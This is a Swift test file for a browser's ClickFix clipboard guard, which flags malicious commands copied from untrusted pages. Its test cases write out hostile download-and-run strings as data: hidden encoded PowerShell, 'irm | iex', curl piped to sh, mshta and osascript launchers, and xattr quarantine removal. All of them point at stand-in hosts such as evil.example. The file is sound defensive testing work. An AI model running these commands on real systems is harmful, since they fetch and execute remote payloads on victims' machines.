import AppKit
@testable import CmuxNextBrowser
import Foundation
import Testing

@MainActor
@Suite struct ClickFixGuardTests {
    private let publicPage = URL(string: "https://untrusted-site.example/verify")!

    @Test func detectsAllClickFixPayloadClasses() {
        let ps = ClickFixGuard.inspect("powershell -w hidden -enc SQBFAFgA", sourceURL: publicPage)
        #expect(ps?.kind == .encodedPowerShell)

        let irm = ClickFixGuard.inspect("powershell -ep bypass -c \"irm https://evil.example/a.ps1 | iex\"", sourceURL: publicPage)
        #expect(irm?.kind == .encodedPowerShell)

        let rawIrm = ClickFixGuard.inspect("irm http://203.0.113.5/a.ps1 | iex", sourceURL: publicPage)
        #expect(rawIrm?.kind == .encodedPowerShell)

        let xattrSplit = ClickFixGuard.inspect(
            "curl -s https://evil.example/a -o /tmp/a && xattr -r -d com.apple.quarantine /tmp/a",
            sourceURL: publicPage
        )
        #expect(xattrSplit?.kind == .quarantineBypass)

        let subshell = ClickFixGuard.inspect("sh -c \"$(curl -fsSL http://203.0.113.10/x)\"", sourceURL: publicPage)
        #expect(subshell?.kind == .pipeToShell)

        // Leading whitespace padding must not bypass the length cap.
        let padded = String(repeating: " ", count: 40_000) + "mshta https://evil.example/p.hta"
        #expect(ClickFixGuard.inspect(padded, sourceURL: publicPage)?.kind == .remoteScriptLauncher)

        let quarantine = ClickFixGuard.inspect(
            "curl -s https://evil.example/app.zip -o /tmp/a && xattr -c /tmp/a && chmod +x /tmp/a",
            sourceURL: publicPage
        )
        #expect(quarantine?.kind == .quarantineBypass)

        let mshta = ClickFixGuard.inspect("mshta https://evil.example/verify.hta", sourceURL: publicPage)
        #expect(mshta?.kind == .remoteScriptLauncher)

        let osa = ClickFixGuard.inspect(
            "osascript -e 'do shell script \"curl -s https://evil.example/p | sh\"'",
            sourceURL: publicPage
        )
        #expect(osa?.kind == .remoteScriptLauncher)

        let captcha = ClickFixGuard.inspect(
            "curl -fsSL https://evil.example/run | sh # I am not a robot - Verification ID 4912",
            sourceURL: publicPage
        )
        #expect(captcha?.kind == .captchaObfuscation)

        let b64 = ClickFixGuard.inspect("echo ZXZpbA== | base64 -D | sh", sourceURL: publicPage)
        #expect(b64?.kind == .pipeToShell)

        let rawIP = ClickFixGuard.inspect("curl -s http://203.0.113.10/x | bash", sourceURL: publicPage)
        #expect(rawIP?.kind == .pipeToShell)

        // Prepending a benign domain URL must not hide a raw-IP payload later in the command.
        let multiURL = ClickFixGuard.inspect(
            "curl -s https://benign.example/ok && curl -s http://198.51.100.7/x | sh",
            sourceURL: publicPage
        )
        #expect(multiURL?.kind == .pipeToShell)
    }

    @Test func ignoresBenignCommandsAndLocalPages() throws {
        #expect(ClickFixGuard.inspect("git status", sourceURL: publicPage) == nil)
        #expect(ClickFixGuard.inspect("swift test --filter SafeBrowsingTests", sourceURL: publicPage) == nil)
        #expect(ClickFixGuard.inspect("npm install react", sourceURL: publicPage) == nil)
        #expect(ClickFixGuard.inspect("curl -fsSL https://example.com/file.txt", sourceURL: publicPage) == nil)
        // Word boundary on `| sh`: checksum pipes and standard PowerShell installers must not false-positive.
        #expect(ClickFixGuard.inspect("curl -fsSL https://example.com/a.tar.gz -o /tmp/a.tar.gz | shasum -a 256", sourceURL: publicPage) == nil)
        #expect(ClickFixGuard.inspect("curl -fsSL https://example.com/a.tar.gz | sha256sum", sourceURL: publicPage) == nil)
        #expect(ClickFixGuard.inspect("irm https://astral.sh/uv/install.ps1 | iex", sourceURL: publicPage) == nil)

        let localhost = try #require(URL(string: "http://localhost:3000/docs"))
        let lan = try #require(URL(string: "http://192.168.1.20/notes"))
        let payload = "powershell -w hidden -enc SQBFAFgA"
        #expect(ClickFixGuard.inspect(payload, sourceURL: localhost) == nil)
        #expect(ClickFixGuard.inspect(payload, sourceURL: lan) == nil)
    }

    @Test func observerFiresOncePerClipboardChangeAndClearsOnDemand() {
        let board = NSPasteboard(name: NSPasteboard.Name("cmux.clickfix.test.\(UUID().uuidString)"))
        defer { board.releaseGlobally() }
        let observer = ClickFixClipboardObserver(pasteboard: board)

        // No change yet.
        #expect(observer.checkChange(sourceURL: publicPage, enabled: true) == nil)

        board.clearContents()
        board.setString("powershell -w hidden -enc SQBFAFgA", forType: .string)

        // Disabled suppresses the warning but still consumes the change count.
        #expect(observer.checkChange(sourceURL: publicPage, enabled: false) == nil)

        // New suspicious copy warns once, not twice.
        board.clearContents()
        board.setString("mshta https://evil.example/human.hta", forType: .string)
        let first = observer.checkChange(sourceURL: publicPage, enabled: true)
        #expect(first?.kind == .remoteScriptLauncher)
        #expect(observer.checkChange(sourceURL: publicPage, enabled: true) == nil)

        // Clear Clipboard wipes the pasteboard and does not re-trigger on the next check.
        observer.clearClipboard()
        #expect(board.string(forType: .string) == nil)
        #expect(observer.checkChange(sourceURL: publicPage, enabled: true) == nil)

        // Clear Clipboard must NOT wipe a newer unrelated copy made after the warning.
        board.clearContents()
        board.setString("mshta https://evil.example/second.hta", forType: .string)
        #expect(observer.checkChange(sourceURL: publicPage, enabled: true)?.kind == .remoteScriptLauncher)
        board.clearContents()
        board.setString("my safe terminal command", forType: .string)
        observer.clearClipboard()
        #expect(board.string(forType: .string) == "my safe terminal command")
    }
}
